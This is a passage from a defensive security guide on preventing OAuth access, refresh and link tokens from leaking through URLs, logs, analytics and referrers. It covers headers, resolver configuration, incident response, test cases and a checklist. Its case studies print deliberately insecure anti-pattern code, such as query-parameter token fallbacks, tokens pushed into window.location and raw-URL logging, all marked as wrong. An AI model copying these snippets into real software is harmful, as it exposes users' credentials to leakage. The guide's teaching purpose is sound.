1. Browser opens /reset-password?challenge=T over HTTPS.
2. Server/application validates format, TTL, and policy; does not execute
   the final action solely on GET.
3. Returns landing page with Referrer-Policy: no-referrer, no-store,
   avoiding third-party resources.
4. If appropriate, moves the code into secure temporary state and redirects to a clean URL.
5. User authenticates/confirms per policy, then POSTs to redeem T exactly once.
6. Revoke/expire code; never write T into logs/analytics.
```

**Important:** redirecting to a clean URL in step 4 **does not erase copies of the token already captured by server/proxy logs or scanners**. It is a secondary mitigation; you must protect the entrypoint and credential lifecycle.

### 11.4. Are Object Storage Signed URLs Like OAuth ATs?

A **pre-signed download URL** may carry a signature/expiry for a specific object. It is also a **URL-based bearer capability**, though not an OAuth access token:

- Restrict the object, method, lifetime, and access permissions strictly to what is needed.
- Never put the URL into public analytics, unnecessary emails, or shared logs.
- Recognize that **anyone holding the URL** during its validity window can download the object per storage policy.
- If early revocation is required, understand the platform's capabilities: rotating signing resources/credentials, deny policies, or proxying via a backend; many signed URLs lack instantaneous per-link revocation.

**Never use signed URLs as a precedent for passing OAuth access tokens via query parameters**; they are different credential types requiring distinct leakage handling.

## 12. Layered Defenses: URLs, HTTP Headers, CSP, Referrer, and Logs

The primary solution is **designing token flows so Bearer ATs/RTs never appear in URLs**. The following measures are **defense in depth**, especially for OAuth callbacks (which still carry authorization codes) and specialized link tokens.

### 12.1. Control and Limitation Matrix

| Control | Risk Reduced | What It Does **Not** Solve |
| --- | --- | --- |
| **`Authorization` header instead of query AT** | AT does not appear in request URLs/history/query logs. | Header can still be logged; XSS in an SPA can steal or use the AT. |
| **BFF + `HttpOnly` cookie** | Keeps AT/RT out of browser JS/URLs. | XSS session riding, CSRF, backend token vault compromise. |
| **`Referrer-Policy: no-referrer`** | Prevents the browser from sending the source URL via `Referer` from that page. | Destination URLs containing tokens, reverse proxy logs, history, sharing, JS exfiltration. |
| **`Cache-Control: no-store`** | Reduces response storage in compliant caches. | Existing URL history/clipboard/logs; does not replace token expiry. |
| **CSP nonce/hash, script restrictions** | Reduces certain classes of script injection and third-party execution. | Misconfigured CSP or compromised trusted scripts, server logs. |
| **Trusted Types (where supported)** | Reduces DOM XSS via dangerous HTML/JS sinks. | Does not prevent proxy logs or legitimate scripts capable of reading URLs. |
| **Redirect URI exact matching** | Reduces code/token diversion to unregistered callbacks. | XSS directly on the callback or tokens in another API's query string. |
| **PKCE `S256`** | Prevents exchanging a solo-intercepted authorization code. | ATs/RTs leaked after issuance; does not protect if the verifier also leaks. |
| **Short AT TTL, narrow scope/audience** | Limits window/permissions when a token is exposed. | Does not prevent initial leakage; does not immediately revoke offline JWTs. |
| **DPoP/mTLS sender constraint** | Prevents replay using only the token string when the attacker lacks the key/cert. | Client compromise or XSS exercising the capability; does not replace revocation. |
| **Log redaction at source** | Reduces credential storage/spread through observability. | Browser history or attackers who already captured links before redaction. |
| **Post-leak token revocation/rotation** | Limits continued use of exposed credentials. | Data already read/exported before revocation, un-updated offline JWT RSs. |

### 12.2. Sample HTTP Response Headers for Callbacks

```http
HTTP/1.1 303 See Other
Location: /dashboard
Referrer-Policy: no-referrer
Cache-Control: no-store
Pragma: no-cache
Content-Security-Policy: default-src 'none'; frame-ancestors 'none'; base-uri 'none'
```

This is an **example redirect response after a callback has been processed successfully**. The exact CSP for a real route must be tested; CSP headers do not erase secrets that previously appeared in URLs from logs. For an HTML callback page that runs JS, design the CSP around the actual scripts rather than copying `default-src 'none'` and expecting the app to run JS.

**Redirect to a clean relative path** like `/dashboard` containing no `code`, `state`, or tokens. Use `303` after POST when appropriate; not all OIDC callbacks use POST. Never perform open redirects based on un-allowlisted parameters.

### 12.3. CSP in SPAs

An SPA can enable CSP nonces/hashes, eliminate unnecessary `unsafe-inline`, minimize third-party scripts, and enable Trusted Types where supported by browsers:

```http
Content-Security-Policy: default-src 'self'; script-src 'self' 'nonce-<per-response-random>'; object-src 'none'; base-uri 'self'; frame-ancestors 'none'
Referrer-Policy: no-referrer
```

**CSP nonces must be random per response**, never static constants; configurations must align with app assets/SDKs. CSP only reduces XSS/exfiltration risk and **never justifies** placing ATs/RTs in URLs.

### 12.4. JavaScript: Cleaning Callback URLs After Processing

Illustrative example for an SPA callback enforcing state/PKCE/issuer via an SDK:

```javascript
async function handleOidcCallback(oidcClient) {
  // The SDK must verify state, issuer, PKCE, and ID Token/nonce if applicable.
  await oidcClient.processAuthorizationCodeCallback(window.location.href);

  // Only reduces how long the query appears in the current URL bar/history.
  // Does not erase copies already recorded by browser/proxy/analytics earlier.
  window.history.replaceState(null, "", "/dashboard");

  // Never send the old location.href to analytics.
  showAuthenticatedUi();
}
```

**Note:** `oidcClient.processAuthorizationCodeCallback` is **pseudocode**, not a standard method name across all OIDC SDKs. If callback handling fails, never establish a session or write an ID Token from the URL into `localStorage` for "manual retry."

### 12.5. Do Not Merely "Strip Query" on the Client After Token Load

An anti-pattern:

```javascript
// WRONG: the credential was already in the URL; other systems may have recorded it.
const accessToken = new URL(location.href).searchParams.get("access_token");
history.replaceState(null, "", "/dashboard");
fetch("/orders", { headers: { Authorization: "Bearer " + accessToken } });
```

This snippet clears the **visible trace**, but **does not fix the flawed design** of issuing an AT via URL. XSS scripts, browsers, proxies, and analytics could have seen the AT before `replaceState` ran.

## 13. Detecting and Preventing APIs from Accepting URL Tokens

When hardening an OAuth Resource Server, prevention does not belong only on the client. **The API should enforce a single supported credential transport and test that alternatives are rejected.**

### 13.1. Rules at the Resource Server

For Bearer APIs:

- Accept **`Authorization: Bearer`** or the configured sender-constrained scheme/profile; never look for `access_token` in the query string.
- If a client sends a token in **both the header and query**, never guess which one takes precedence; reject the ambiguity and log a safe token-free event.
- If a request includes an unexpected `access_token` query parameter, **reject early** (`400` or error per API profile) without echoing the value.
- Never add fallbacks like "if header is missing, read `request.getParameter("token")`," as that reopens the leakage path.
- Never trust a self-asserted `X-Authorization` header or query token from an unauthenticated proxy.
- Still validate the token at the RS: issuer, audience, type, expiry, scope, revocation/sender proof, and resource permissions.

**RFC 6750 does describe the query method**, so rejecting it is a **system-level hardening policy** aligned with best practices—do not claim "query does not exist in the RFC."

### 13.2. Spring Security: Extract Bearer Only from Header

Spring Security Resource Server generally supports configuring a `BearerTokenResolver`. **Pseudo-realistic Java/Spring Security** example:

```java
// Imports/configuration classes must be checked against your Spring Security version.
@Bean
BearerTokenResolver bearerTokenResolver() {
    DefaultBearerTokenResolver resolver = new DefaultBearerTokenResolver();

    // Disallow Bearer tokens in URI query parameters.
    resolver.setAllowUriQueryParameter(false);

    // Disallow Bearer tokens in form-encoded bodies.
    resolver.setAllowFormEncodedBodyParameter(false);

    return resolver;
}

@Bean
SecurityFilterChain apiSecurity(HttpSecurity http,
                                BearerTokenResolver bearerResolver)
        throws Exception {
    http
        .securityMatcher("/api/**")
        .authorizeHttpRequests(auth -> auth
            .anyRequest().authenticated())
        .oauth2ResourceServer(oauth2 -> oauth2
            .bearerTokenResolver(bearerResolver)
            .jwt(Customizer.withDefaults()));
    return http.build();
}
```

**Actual APIs may vary across Spring versions**; consult the documentation for the dependency in use. The goal is **never actively reading ATs from URLs**. When an API supports multiple token formats, select the corresponding JWT decoder/opaque introspector without relaxing transport policy.

### 13.3. Testing Query Bearer Rejection

```http
GET /api/orders?access_token=<test-bearer-token> HTTP/1.1
Host: api.example.com
```

Expected: **the request is not authenticated by the query bearer token** and returns no data based solely on a URL token. Depending on resolver/filter setup, the endpoint may return `400` for credential in a disallowed location or `401` for missing valid header; tests must assert the contract. Most importantly: **never accept the query token and never log it**.

### 13.4. Are Gateway Reject + Redaction Enough?

**Not enough** if the gateway can be bypassed or upstream already logged the query before the filter ran:

- Early edge rejection reduces credential copies, though some edge access logs may still have received the URL.
- The RS must enforce its own transport policy or trust the gateway across a protected boundary (mTLS/network ACL/verified identity headers) with no direct bypass access.
- Filtering responses cannot revoke tokens already sitting in old logs; an incident process is required.
- Never return the raw query in error messages to "help developers."

### 13.5. Never Log `request.getRequestURL()`/`getQueryString()` Directly

Safer logging example for a known route:

```java
// Log only metadata without raw queries or dynamic paths.
audit.info("api_request method={} route={} status={} correlation={}",
    request.getMethod(),
    "GET /api/orders",
    response.getStatus(),
    safeCorrelationId);

// Anti-pattern: can log bearer tokens in the query string.
// audit.info("URL: " + request.getRequestURL() + "?" + request.getQueryString());
```

**Do not hard-code the route tag `GET /api/orders` for every endpoint** in a real application; retrieve a **framework-verified route template** or allowlist, avoiding path parameters containing tokens or PII. Structured logging must exclude `Authorization`, `Cookie`, and token endpoint bodies.

## 14. Incident Response When URL Token Leakage Is Detected

Do not simply fix the code generating the URL and consider the incident closed. Assess **what tokens were issued, their remaining lifetime, where the URL was recorded, and whether an attacker could have accessed resources**.

### 14.1. Step-by-Step Playbook

```mermaid
flowchart TD
    D["Token detected in URL/logs"] --> T["Classify credential<br/>AT, RT, ID Token, code, link token"]
    T --> B["Identify issuer/client/audience/scope<br/>and expiry via trusted metadata"]
    B --> S["Stop new leakage<br/>remove query, disable unsafe logging/analytics"]
    S --> R{"Is credential still usable?"}
    R -- Yes / uncertain --> X["Revoke token/family/grant as appropriate<br/>or rotate/reissue per policy"]
    R -- No --> C["Audit copies, leak window<br/>and anomalous access signs"]
    X --> E["Verify RS enforcement<br/>and event/cache propagation"]
    E --> C
    C --> P["Handle logs, backups, tickets<br/>per retention/incident policy"]
    P --> F["Fix root cause and add regression tests"]
    F --> A["Audit and lessons learned"]
```

**Never paste raw tokens** into chats/tickets to ask "is this token valid?"; use safe references/HMACs from a trusted system or restricted security tooling. "Testing the token" against production APIs can trigger unnecessary access and leave additional credential traces.

### 14.2. Differentiated Handling by Token Type

| Exposed Credential | Response Priority |
| --- | --- |
| **Bearer access token** | Revoke AT if AS/RS supports it; assess denylist/introspection/offline JWT window; check audience, scope, client, and suspicious API requests. |
| **Refresh token** | Prioritize revoking the RT **and its corresponding rotation family/grant** if successors may be used; assess new ATs minted before/during/after the incident. |
| **OIDC ID Token** | Not used as an AT; assess PII exposure, login/session replay, or token confusion at the RP; rotate/revoke sessions as needed; do not assume revoking an AT "revokes the ID Token" generically. |
| **Authorization code** | Determine if the code is expired/consumed and whether PKCE/redirect/client bindings held; if exchanged unauthorized, handle the resulting ATs/RTs. |
| **Session token/cookie ID** | Invalidate server-side session, rotate session ID, and assess CSRF/hijacking; do not merely delete the browser cookie. |
| **Reset/magic link token** | Invalidate the one-time challenge, issue a fresh link, and check for scanner/attacker redemption. |
| **Pre-signed object URL** | Restrict object access, evaluate storage invalidation/cutoff capabilities, rotate signing credentials if needed, and handle downloaded data. |

### 14.3. Unexpired AT Status: Never Promise Instant Revocation

Example:

```text
10:00  Bearer AT leaks via ?access_token=...
10:01  AS commits AT revocation
10:02  Orders API JWT-only validator verifies signature, aud, exp -> PASS
10:15  Token reaches exp, RS finally rejects (without revocation checks)
```

If the RS only verifies offline, **an AS database revocation does not block the AT at the API**. Blocking before `exp` requires a denylist by `jti`/token reference, grant/session version checks, opaque introspection, revocation events + cache invalidation, or equivalent controls. For high-risk APIs, verify token status **close to operation time** per policy; if the status backend is unavailable, fail closed if that is the contract.

### 14.4. RT Revocation and Reuse Detection

An RT that ever appeared in a URL may have been copied. If the AS uses refresh token rotation:

```text
RT0 (ROTATED) -> RT1 (ACTIVE) -> RT2 (ACTIVE after a subsequent refresh)
```

**Do not revoke only RT0** if it was already rotated while successors RT1/RT2 remain usable. Revoke the token family/grant at the appropriate scope per AS capability, block new issuance, audit issued ATs, and handle RT reuse per policy. An RFC 7009 `200 OK` response for an unknown/rotated token **does not itself prove the family is invalidated**.

### 14.5. Tracing Without Leaking More Tokens

- Attach **correlation IDs**, event IDs, and safe token/grant references.
- Never store raw bearer credentials in investigations; restrict who and which tools can view logs likely containing tokens.
- Check log creation/sync timestamps, retention, CDN/WAF/APM copies, backups, and support tickets.
- Search for API activity matching audience/scope/token reference **within authorized scope**; do not assume zero access when logs are missing.
- Notify responsible owners and users per incident/security/privacy policy, avoiding overstatement or claiming data was wiped without proof.

## 15. Case Studies: Three Incidents and Root-Cause Fixes

### 15.1. SPA Pushes AT into `window.location` for "Page Navigation"

Anti-pattern code:

```javascript
// UNSAFE: turns the AT into a URL query parameter.
window.location.assign("/dashboard?access_token=" +
  encodeURIComponent(accessToken));
```

**Problems:**

1. The browser may store the URL in history.
2. The dashboard may load analytics before clearing the query.
3. Proxies, APM, or servers log the request target.
4. Another tab or the user may copy the link.
5. Whether JWT or opaque, the token remains a usable Bearer credential if the RS accepts it.

**Proper design:** The SPA keeps tokens in runtime/storage aligned with its threat model and calls APIs via headers, or uses a BFF with session cookies. Instead of passing ATs via URLs when navigating routes, pass **non-sensitive UI state** via a router/state manager. If a leak occurred, revoke/rotate affected tokens and audit where the URL persisted.

### 15.2. OAuth Callback Loads Analytics Before Processing `code`

The application receives:

```text
https://portal.example.com/callback?code=K&state=S
```

The callback HTML automatically loads a third-party analytics SDK, which sends `location.href` in an event. Authorization code K and state S reach the vendor before the app exchanges the code.

**Accurate analysis:**

- This is **authorization code leakage**, not identical to Bearer AT leakage.
- PKCE `S256` and confidential client authentication reduce an attacker's ability to exchange the standalone code; if the verifier/client credential leaks alongside it, risk rises sharply.
- State and redirect validation remain necessary against login CSRF/AS mix-up.
- Fix by moving the callback to a **server-side handler** that exchanges the code and redirects cleanly, or a minimal SPA callback with zero analytics until the code is processed and cleared from the URL.
- Redact callback queries in logs/observability, and check vendor retention and real impact.

**Never switch from `code` to an `access_token` query** to "save a round trip." That strips away the protection of Code + PKCE.

### 15.3. Bearer Token in a QR/Deep Link

A development team wants users to scan a QR code to log into a TV:

```text
myapp://login?access_token=<AT>
```

QR codes can be photographed, browsers/OSes receiving deep links can log URLs, and another app's handler could be misregistered depending on the OS. **An AT in a deep link is still URL/token leakage** even if it is not an HTTPS web URL.

**Proper design:** Use **OAuth 2.0 Device Authorization Grant (RFC 8628)** with `user_code`/`verification_uri` or a platform-appropriate flow, rather than copying a phone's AT to a TV via QR. In device flow:

- The device keeps **`device_code`** secret; the user enters `user_code` on a trusted AS page.
- The user verifies the code/client/device before consenting, defending against remote-device phishing.
- The client polls the token endpoint per `interval` and `expires_in`, receiving an AT only after approval.
- Never embed raw `device_code` or AT/RT into QR codes.

`verification_uri_complete` may carry the **user code** per RFC 8628, which is a **controlled short-lived verification code**, not an AT/RT.

### 15.4. Java Gateway Uses Query Fallback "for Easier Testing"

Middleware:

```java
// ANTI-PATTERN — never do this in a modern OAuth Resource Server.
String token = request.getHeader("Authorization");
if (token == null) {
    token = request.getParameter("access_token");
}
```

This turns the AT query into a de facto official interface that is hard to retire: clients start saving bookmarks, curl commands, monitoring probes, and integration tests with tokens in URLs.

**Root-cause fix:**

1. Enforce a policy allowing only Bearer headers or sender-constrained auth schemes.
2. Instrument the **count of requests using query bearer** without logging token values.
3. Give clients a firm migration deadline; never keep the fallback indefinitely.
4. Remove the query resolver; have the API reject query credentials with neutral errors.
5. Test the gateway, direct RS routes, CDN logs, and metrics.

### 15.5. Password Reset Link Prefetched

A service generates a link:

```text
https://identity.example.com/reset?challenge=T
```

An email scanner automatically sends a GET, consuming token T. The user sees "link expired" despite never clicking it. Worse, the system might create a session or mutate state directly on GET.

**Fix:** Separate the GET landing page from an intentional POST confirmation, use one-time codes, short TTLs, rate limiting, link-specific policies, anti-CSRF, and load no third-party resources on the landing page. For highly sensitive actions, add user authentication/step-up rather than relying solely on possession of the link. **Never use OAuth ATs/RTs in reset links.**

## 16. Test Matrix Against URL Token Leakage

Simulated environment:

```text
Issuer/AS:        https://identity.example.com
RP/BFF:           https://portal.example.com
Resource Server:  https://api.example.com, aud=api://orders
OAuth client:     portal-bff or public SPA per test
Access token:     AT_TEST (dummy value, never production)
Refresh token:    RT_TEST (dummy value)
Auth code:        CODE_TEST (one-time, PKCE-bound)
API Policy:       Bearer Authorization header only
```

| Test Case | Expected Result |
| --- | --- |
| `GET /orders?access_token=AT_TEST` with no Authorization header. | Does not authenticate via query token; returns API-appropriate error and no data. |
| `GET /orders` + valid `Authorization: Bearer AT_TEST`. | RS validates token/issuer/audience/scope/object per profile before allowing access. |
| Request with token in **both header and query**. | Rejects ambiguity/fallback; logs no raw value. |
| Request with `?refresh_token=RT_TEST` to Orders API. | RS does not accept RT as an API credential; rejects/logs safely. |
| Request with `?id_token=...` to Resource Server. | Does not treat ID Token as OAuth AT; rejects token-purpose confusion. |
| Request with token in path `/orders/<AT_TEST>`. | Does not use path as credential; routes/logs/traces record no secret. |
| URL query parameter with variant names `jwt`/`auth`/`session_key`. | Security review catches credential semantics, not only regex for `access_token`. |
| OAuth callback receives valid `code`/`state`. | RP verifies transaction/PKCE, exchanges code once, then redirects cleanly. |
| OAuth callback with invalid/missing `state`. | RP rejects; does not exchange code or create a session. |
| OAuth callback with already-used code. | AS rejects code reuse; does not issue tokens a second time. |
| Authorization code leaks, but attacker lacks PKCE verifier. | Token endpoint refuses to issue tokens for a solo-intercepted code. |
| Both authorization code and PKCE verifier leak. | Threat-model test identifies high risk; does not claim PKCE protects on its own. |
| OAuth redirect URI is an unregistered external URL. | AS rejects; does not deliver authorization response to external target. |
| `returnUrl` contains an open redirect to an attacker domain. | Client rejects/allowlists; does not forward code/token to attacker. |
| Callback page has external analytics script accessing `location.href` before cleanup. | Security test FAILS; third party must not receive `code`/`state`. |
| Callback sets `Referrer-Policy: no-referrer` and `no-store`. | Browser suppresses referrer/response caching per policy; does not claim existing logs are erased. |
| Same-origin navigation from URL containing AT query under permissive referrer policy. | Test detects potential full-URL exposure to destination/logs and removes the AT query. |
| Cross-origin navigation with `strict-origin-when-cross-origin`. | Browser normally sends only origin over HTTPS→HTTPS; do not assume all queries leak via Referer. |
| Cross-origin with `unsafe-url` when source URL has AT. | Test detects path/query leakage risk in Referer; updates policy and removes URL token. |
| URL contains fragment `#access_token=...`. | Server request target lacks fragment; JS/XSS/extensions can still read it; test marks unsafe. |
| SPA calls `history.replaceState` after receiving a token query. | Visible URL is cleaned, but test notes prior logs/history may still hold copies. |
| Gateway logs `$request_uri` containing AT query. | Security QA FAILS; must redact/block query at source. |
| APM logs `http.url`/`url.full` containing AT query or callback code. | QA FAILS; span attributes must be sanitized. |
| Logger writes raw `Authorization` despite clean URL. | QA FAILS; moving transport to header does not replace header protection. |
| CDN cache ignores query on personalized API. | No cross-user response leak; cache authorization policy is correct. |
| Browser copies AT-bearing URL to chat/link preview. | Incident process detects leak, revokes/rotates appropriately, stops emitting token URLs. |
| AT leaks and AS revokes, but RS uses offline JWT. | Test shows AT may still be accepted until `exp`; never promise instant revocation. |
| AT revoked and RS has updated denylist/introspection. | RS rejects with `401 invalid_token` per profile. |
| RT leaks; RT0 already rotated to RT1. | Revokes family/grant appropriately; does not treat `200` for RT0 as proof RT1 is dead. |
| DPoP-bound AT leaks while private key/proof stays safe. | Test verifies RS rejects bearer-only replay; separate revocation policy still applies. |
| Magic/reset link opened via GET by email scanner. | Does not change password/create session/consume challenge on prefetch alone. |
| Magic link submitted after user confirmation. | Validates TTL, single-use, rate limit, CSRF/context, and subject binding. |
| Pre-signed object URL shared. | Tests object/method/TTL limits; does not treat as OAuth AT or inherently instant-revocable. |
| API request has valid AT but wrong `aud`/scope/tenant. | RS rejects rather than checking Bearer transport alone. |
| Server-side BFF token vault compromised. | Incident plan still revokes/rotates AT/RT and sessions even without browser URL tokens. |

### 16.1. Use Dummy Test Vectors Instead of Real Credentials

You do not need production tokens to prove an API **rejects `?access_token=`**. Use a dummy `AT_TEST` string and verify:

```text
Input:  /api/orders?access_token=AT_TEST
Output: Returns no authenticated data from the query parameter.
Logs:   Do not record "AT_TEST", raw query, or full URL containing token.

Input:  /oauth/callback?code=CODE_TEST&state=STATE_TEST
Output: Callback passes only if code/state/PKCE belong to the test transaction.
Logs:   Do not record "CODE_TEST" or "STATE_TEST".
```

In integration tests, ensure **gateway logs, APM/traces, and application logs** are all inspected (within authorized test scope), not just HTTP response statuses.

### 16.2. Testing Callback Timing

Build an intentionally slow callback page with a third-party analytics test stub. If the stub receives raw `location.href` containing the code, the test must FAIL. After removing the SDK or handling the callback at the BFF with a clean redirect before rendering, rerun and confirm no raw code appears in telemetry.

**Note:** `302/303` callbacks can also have their URLs logged by reverse proxies on the pre-redirect request; test the **edge tier** and redaction separately.

## 17. Common Misconceptions and Anti-Patterns

| Anti-Pattern / Misconception | Why It Is Wrong | Proper Approach |
| --- | --- | --- |
| "HTTPS makes `?access_token=` safe." | TLS does not stop edge/server logs, browser history, link sharing, or same-origin scripts. | AT in `Authorization` header, HTTPS, and log redaction. |
| "Fragments aren't sent to the server, so RTs are safe there." | Fragments still leak via JS/XSS/extensions/history/sharing. | Never transport RTs in URLs; use token endpoint body and proper storage. |
| "JWT payloads are encrypted, so URL leakage is harmless." | JWS JWTs are usually signed only, not encrypted; even opaque bearer credentials are usable. | Protect both JWTs and opaque tokens; enforce audience/scope/TTL/revocation. |
| "Changing `?access_token=` to `/access_token/<AT>` fixes it." | The path still appears in request targets, logs, and history. | Use headers or BFF architecture. |
| "Renaming the parameter to `session_key` is enough." | Attackers/logs still see the value; security depends on semantics, not parameter names. | Never pass credentials in URLs. |
| "`Referrer-Policy: no-referrer` is all we need." | Does not stop logs, destination URLs, JS, clipboard, or extensions. | Remove URL tokens; referrer policy is only defense in depth. |
| "We called `history.replaceState`, so the token never leaked." | The URL may have been recorded before JS cleanup ran. | Never put tokens in URLs; revoke if leaked. |
| "CORS protects Bearer tokens in URLs." | CORS only governs browser response sharing; it does not block logs/history or non-browser clients. | Proper transport, headers, and RS authentication. |
| "`Cache-Control: no-store` deletes tokens everywhere." | Affects response caching only; does not erase request logs/history. | Log redaction, TTL/revocation, and token-free URL design. |
| "PKCE makes access tokens in URLs safe." | PKCE protects authorization code exchange, not ATs/RTs after issuance. | Code Flow + PKCE, with AT/RT in back-channel/headers/storage. |
| "Any OAuth code in a callback query is a bug." | Code Flow intentionally sends `code` over the front-channel with dedicated bindings. | Proper flow, redaction, `state`, PKCE, single use, clean redirect. |
| "Enable implicit `response_type=token` to avoid a backend." | Delivering Bearer ATs via fragment/front-channel increases token exposure. | Authorization Code + PKCE; consider BFF. |
| "`Authorization` headers can't be logged." | Reverse proxies/APMs can capture headers. | Redact `Authorization`, `Cookie`, and token endpoint bodies at every layer. |
| "Deleting AT from `localStorage` revokes the token." | Copies held by an attacker can still call the RS. | AS-side revocation, verify RS enforcement, and rotate tokens when needed. |
| "Revoking old RT0 kills all successor RTs." | The refresh family may still hold newer RTs; RFC 7009 returns 200 for unknown tokens. | Revoke family/grant per AS capability; handle rotation races. |
| "AS database revocation blocks JWT ATs at the RS instantly." | Offline RS verifiers are unaware of revoked state. | Denylist/grant check/introspection, or document valid-until-expiry window. |
| "Put OAuth tokens in URLs because signed links are also tokens." | Signed object URLs are task-scoped bearer capabilities; they do not justify OAuth ATs/RTs in URLs. | Use link-specific tokens only when truly needed with a clear threat model. |
| "One-time reset links can execute their action directly on GET." | Link prefetchers/scanners may trigger them before the user does. | GET landing + intentional POST confirmation, single-use/TTL/rate limit. |
| "SIEM redaction alone is enough." | Proxies, APM, and origin logs already hold the credential. | Redact at the source and enforce retention/access controls. |
| "A token with `orders:read` scope can read every order." | Scopes do not replace owner/tenant/object authorization. | RS checks `iss`/`aud`/scope/expiry/revocation and per-resource permissions. |

## 18. Self-Check Questions

1. Why does putting a Bearer access token in a URL query pose a risk even over HTTPS?
2. How do query, path, and fragment differ regarding presence in the HTTP request target?
3. Can fragments leak into `Referer`? If not, why are fragments still unsafe for holding RTs?
4. Under the default `strict-origin-when-cross-origin`, what part of the referrer is typically sent on HTTPS→HTTPS cross-origin navigation? Is the full query always sent?
5. Which leakage paths does `Referrer-Policy: no-referrer` address? Does it erase browser history or server logs?
6. Why does RFC 6750 define the query transport method yet advise against using it?
7. Which header should APIs use for OAuth Bearer access tokens?
8. Is the HTTP body of the token endpoint allowed to carry a refresh token? Which endpoint is appropriate?
9. Does having an authorization code in a callback query mean the access token was exposed on the front-channel?
10. Which risks does PKCE `S256` mitigate, and which does it not?
11. Why must `state`, expected issuer, and redirect URI be validated in addition to PKCE?
12. Does `history.replaceState` guarantee a token in the URL was never logged?
13. Why can analytics calling `location.href` on a callback leak the authorization code?
14. Why can a reverse proxy see path/query even when client–gateway uses HTTPS?
15. How does a BFF reduce AT/RT exposure in the browser without completely solving XSS?
16. How does a password-reset URL carrying a one-time challenge differ from an OAuth AT?
17. Why should magic/reset links not perform their final action solely on GET?
18. When a token leaks into logs, is fixing the source code enough to close the incident?
19. If the AS revokes a JWT AT but the RS only verifies offline, how long can the token keep working?
20. Do DPoP/mTLS allow skipping revocation when a token is exposed?
21. If an application moves `?access_token=` to `/orders/<access-token>`, is that fundamentally safer?
22. Why should the server reject Bearer queries if the system chose to support headers only?
23. A user sends a signed download URL to someone else: is that an OAuth AT, and who can download the file?
24. Can a token with the right scope and unrevoked status access objects belonging to another tenant?

**Suggested answers:**

1. HTTPS only protects TLS transport; tokens can still enter logs, history, copies/shares, analytics, and TLS termination points.
2. Path/query travel to the HTTP server, while fragments normally do not; all three can still be visible in the browser URL or other client surfaces.
3. Fragments are not sent in standard `Referer` headers, but JS/XSS/extensions/history/sharing can still observe them.
4. Typically only the **origin** is sent on cross-origin HTTPS→HTTPS; you cannot claim the full query always leaks. Other policies can alter this.
5. Reduces `Referer` leakage; does not remove URLs from logs/history/analytics or destination URLs containing tokens.
6. RFC 6750 includes it for compatibility while noting URL logging/recording risks and recommending against it.
7. `Authorization: Bearer <access_token>` over HTTPS, matching supported RS profiles.
8. Yes, in `POST /token` at the AS with `grant_type=refresh_token`; bodies and logs must still be protected.
9. No. A code is a one-time credential requiring PKCE/client binding to exchange for tokens; it is not a Bearer AT that directly calls APIs.
10. PKCE protects code interception/exchange; it does not protect ATs/RTs after issuance or XSS stealing both code **and** verifier.
11. `state` prevents callback injection/login CSRF, issuer binding mitigates mix-up, and redirect URI restricts where authorization responses can go.
12. No. It cleans the current URL/history entry after JS runs, not request logs or previously created copies.
13. Analytics may transmit `code`/`state` to the vendor before the RP processes the callback.
14. TLS typically terminates at the gateway/proxy; that component sees the request target and can log or forward it.
15. A BFF keeps tokens server-side, but XSS can still use the active session to send API requests; the backend vault also needs protection.
16. A link challenge serves a single action, has short TTL/single use, and is not an AT/RT granting broad API access.
17. Email scanners/prefetchers may GET the link, consuming the token or triggering unintended user actions.
18. No. You must revoke/rotate, verify RS enforcement, review access history, handle logs/backups/tickets, and monitor the incident.
19. Until `exp` (accounting for clock-skew policy) if no revocation-aware check exists.
20. No. Sender-constraining reduces replay when an attacker lacks the key/cert, but does not replace revocation.
21. No. The path still appears in request targets, logs/history, and redirects.
22. To avoid maintaining an insecure transport, prevent fallback/ambiguity, and stop clients from depending on query tokens.
23. It is not an OAuth AT; it is a signed bearer capability scoped by object/method/TTL, and anyone with the valid URL can access it per policy.
24. No. The RS must also verify audience, scope, owner/tenant, and object-level authorization against business data.

## 19. Implementation Checklist for Preventing URL Token Leakage

### 19.1. Token Issuance and Transport

- [ ] Send OAuth Bearer ATs to RSs via the **`Authorization` header**, never via `?access_token=`, path, or fragment.
- [ ] Send refresh tokens only to the **AS token endpoint** in standard grant/request bodies, never in links, emails, or redirects.
- [ ] Never use OIDC ID Tokens as API ATs or place them arbitrarily in URLs.
- [ ] New Authorization Code Flows use **PKCE `S256`**, `state`, and issuer/redirect bindings per profile.
- [ ] Do not deploy implicit flow to emit Bearer ATs in fragments for new applications when Code + PKCE fits.
- [ ] ATs have narrow `aud`/scopes, appropriate TTLs, and revocation/sender-constraining per threat model.
- [ ] Never put raw OAuth ATs/RTs into QR codes, custom URIs/deep links, or post-logout redirects.

### 19.2. Browser, Callback, and BFF

- [ ] Callbacks receive only `code`/`state` (or profile-valid responses), processed by a trusted RP/SDK before establishing a session.
- [ ] Callbacks set **`Referrer-Policy: no-referrer`**, proper cache policies, and restrict third-party resources prior to processing.
- [ ] After callback processing, redirect to a **clean URL** without code/state/tokens; recognize that cleanup does not erase older logs.
- [ ] **`redirect_uri`** uses exact-match/allowlist per AS registration; block open redirects and unsafe `returnUrl` values.
- [ ] SPAs never send full `location.href` to analytics or third-party trackers when URLs carry transaction values.
- [ ] If using a BFF, keep ATs/RTs server-side in a token vault; browser uses `Secure`/`HttpOnly`/`SameSite` session cookies as appropriate.
- [ ] Browser sessions have CSRF/Origin protections, session rotation/logout, and XSS defenses (CSP/Trusted Types where supported).
- [ ] Public SPAs/native apps embed no shared client secrets; use public client profiles/PKCE and RT replay protections per RFC 9700.

### 19.3. Proxy, Resource Server, and Observability

- [ ] APIs do not support bearer token query/path fallbacks; resolvers and routes reject credentials in disallowed locations.
- [ ] Resource Servers still verify `iss`, `aud`, type, `exp`, scope, revocation/sender proof, and object-level authorization.
- [ ] Gateway/CDN/WAF/access logs **never record raw queries containing tokens/codes**; sanitize early before logging/export.
- [ ] Never log `Authorization`/`Cookie` headers, token endpoint bodies, client secrets, or code verifiers in APM/errors.
- [ ] Use safe route templates/structured metadata for metrics; never use raw URLs as labels.
- [ ] Control HTTP caching of private/authenticated API responses and callback/token-related responses.
- [ ] Never assume `Referrer-Policy` or `Cache-Control` solves all leak vectors; pair with proper token transport design.
- [ ] Test both gateway and direct RS routes/gRPC/internal endpoints so protections cannot be bypassed.

### 19.4. Link-Tokens and URL Exceptions

- [ ] Reset/magic/invite links use **dedicated task-specific tokens** with high entropy, short TTLs, single use, and rate limiting.
- [ ] Never perform the final action on **GET** alone if scanners/link previews could trigger it.
- [ ] Landing pages load no third-party analytics prior to verification; enable appropriate referrer/cache policies.
- [ ] When signed download URLs are needed, restrict object/method/TTL and verify the storage platform's actual revocation capabilities.
- [ ] Never use link-token exceptions as an excuse to pass OAuth ATs/RTs via URLs.

